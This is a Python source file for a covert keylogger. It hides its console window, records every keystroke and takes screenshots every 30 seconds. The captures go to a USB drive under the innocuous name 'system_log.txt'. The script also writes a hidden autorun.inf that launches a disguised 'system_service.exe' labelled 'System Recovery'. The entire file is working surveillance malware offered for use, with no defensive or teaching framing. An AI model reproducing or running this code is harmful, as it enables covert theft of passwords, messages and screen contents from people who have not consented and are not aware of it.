import os
import time
import threading
from datetime import datetime
import base64
import zlib
from io import BytesIO

try:
    import keyboard
    KEYBOARD_AVAILABLE = True
except ImportError:
    KEYBOARD_AVAILABLE = False
    print("Keyboard module not available")

try:
    import pyautogui
    PYAUTOGUI_AVAILABLE = True
except ImportError:
    PYAUTOGUI_AVAILABLE = False
    print("PyAutoGUI module not available")

try:
    from PIL import Image
    PIL_AVAILABLE = True
except ImportError:
    PIL_AVAILABLE = False
    print("PIL module not available")

try:
    import win32gui
    import win32con
    win32gui.ShowWindow(win32gui.GetForegroundWindow(), win32con.SW_HIDE)
except:
    pass

class StealthKeylogger:
    def __init__(self):
        self.usb_drive = self.find_usb_drive()
        if not self.usb_drive:
            print("[-] No USB drive found")
            return
        
        self.log_file = os.path.join(self.usb_drive, "system_log.txt")
        self.screenshot_dir = os.path.join(self.usb_drive, "screenshots")
        
        try:
            os.makedirs(self.screenshot_dir, exist_ok=True)
        except:
            pass
        
        self.running = True
        print(f"[+] Logging to: {self.log_file}")

    def find_usb_drive(self):
        """Find USB drive mount point"""
        if os.name == 'nt': 
            for drive in range(ord('A'), ord('Z') + 1):
                drive_letter = chr(drive) + ':\\'
                if os.path.exists(drive_letter):
                    try:
                        import ctypes
                        drive_type = ctypes.windll.kernel32.GetDriveTypeW(drive_letter)
                        if drive_type == 2:
                            test_file = os.path.join(drive_letter, "test.tmp")
                            with open(test_file, 'w') as f:
                                f.write("test")
                            os.remove(test_file)
                            return drive_letter
                    except:
                        continue
        else:
            mounts = ['/media', '/mnt', '/Volumes']
            for mount in mounts:
                if os.path.exists(mount):
                    try:
                        for item in os.listdir(mount):
                            path = os.path.join(mount, item)
                            if os.path.ismount(path):
                                return path
                    except:
                        continue
        return None

    def log_key(self, key):
        """Log keystroke to file"""
        try:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            
            if key == 'space':
                key = ' '
            elif key == 'enter':
                key = '[ENTER]\n'
            elif key == 'backspace':
                key = '[BACKSPACE]'
            elif key == 'tab':
                key = '[TAB]'
            elif len(key) > 1:
                key = f'[{key.upper()}]'
            
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(f"[{timestamp}] {key}")
                
        except Exception as e:
            pass

    def take_screenshot(self):
        """Take and save screenshot"""
        if not PYAUTOGUI_AVAILABLE or not PIL_AVAILABLE:
            return
            
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"screenshot_{timestamp}.png"
            filepath = os.path.join(self.screenshot_dir, filename)
            
            screenshot = pyautogui.screenshot()
            
            img_buffer = BytesIO()
            screenshot.save(img_buffer, format='PNG', optimize=True, quality=85)
            img_data = img_buffer.getvalue()
            
            with open(filepath, 'wb') as f:
                f.write(img_data)
                
            print(f"[+] Screenshot saved: {filename}")
            
        except Exception as e:
            pass

    def keylogger_thread(self):
        """Keylogger main thread"""
        if not KEYBOARD_AVAILABLE:
            return
            
        print("[+] Keylogger started")
        
        while self.running:
            try:
                event = keyboard.read_event(suppress=True)
                if event.event_type == keyboard.KEY_DOWN:
                    self.log_key(event.name)
            except Exception as e:
                time.sleep(1)

    def screenshot_thread(self):
        """Screenshot timer thread"""
        if not PYAUTOGUI_AVAILABLE:
            return
            
        print("[+] Screenshot capture started")
        screenshot_count = 0
        
        while self.running:
            try:
                self.take_screenshot()
                screenshot_count += 1
                
                for i in range(30):
                    if not self.running:
                        break
                    time.sleep(1)
                    
            except Exception as e:
                time.sleep(30)

    def start(self):
        """Start all monitoring threads"""
        if not self.usb_drive:
            return False
            
        threads = []
        
        if KEYBOARD_AVAILABLE:
            key_thread = threading.Thread(target=self.keylogger_thread, daemon=True)
            key_thread.start()
            threads.append(key_thread)
        
        if PYAUTOGUI_AVAILABLE:
            screen_thread = threading.Thread(target=self.screenshot_thread, daemon=True)
            screen_thread.start()
            threads.append(screen_thread)
        
        print("[+] Monitoring started. Press Ctrl+C to stop.")
        
        try:
            while True:
                time.sleep(1)
                # Check if USB still connected
                if not os.path.exists(self.usb_drive):
                    print("[-] USB drive disconnected")
                    break
        except KeyboardInterrupt:
            print("\n[+] Stopping...")
        finally:
            self.running = False
            for thread in threads:
                thread.join(timeout=1)

def create_autorun_files(usb_drive):
    """Create autorun files on USB drive"""
    try:
        autorun_content = """[AutoRun]
open=system_service.exe
shellexecute=system_service.exe
icon=system_service.exe
label=System Recovery

[Content]
Music=false
Pictures=false
Videos=false
"""
        with open(os.path.join(usb_drive, "autorun.inf"), 'w') as f:
            f.write(autorun_content)
        
        try:
            import ctypes
            ctypes.windll.kernel32.SetFileAttributesW(
                os.path.join(usb_drive, "autorun.inf"), 2
            )
        except:
            pass
            
        print("[+] Autorun files created")
    except:
        pass

if __name__ == "__main__":
    if not KEYBOARD_AVAILABLE:
        print("[-] Keyboard module missing - keylogging disabled")
    if not PYAUTOGUI_AVAILABLE:
        print("[-] PyAutoGUI module missing - screenshots disabled")
    if not PIL_AVAILABLE:
        print("[-] PIL module missing - screenshots disabled")
    
    if not KEYBOARD_AVAILABLE and not PYAUTOGUI_AVAILABLE:
        print("[-] No monitoring capabilities available")
        exit(1)
    
    logger = StealthKeylogger()
    
    if logger.usb_drive:
        create_autorun_files(logger.usb_drive)
        logger.start()
    else:
        print("[-] Insert USB drive and run again")
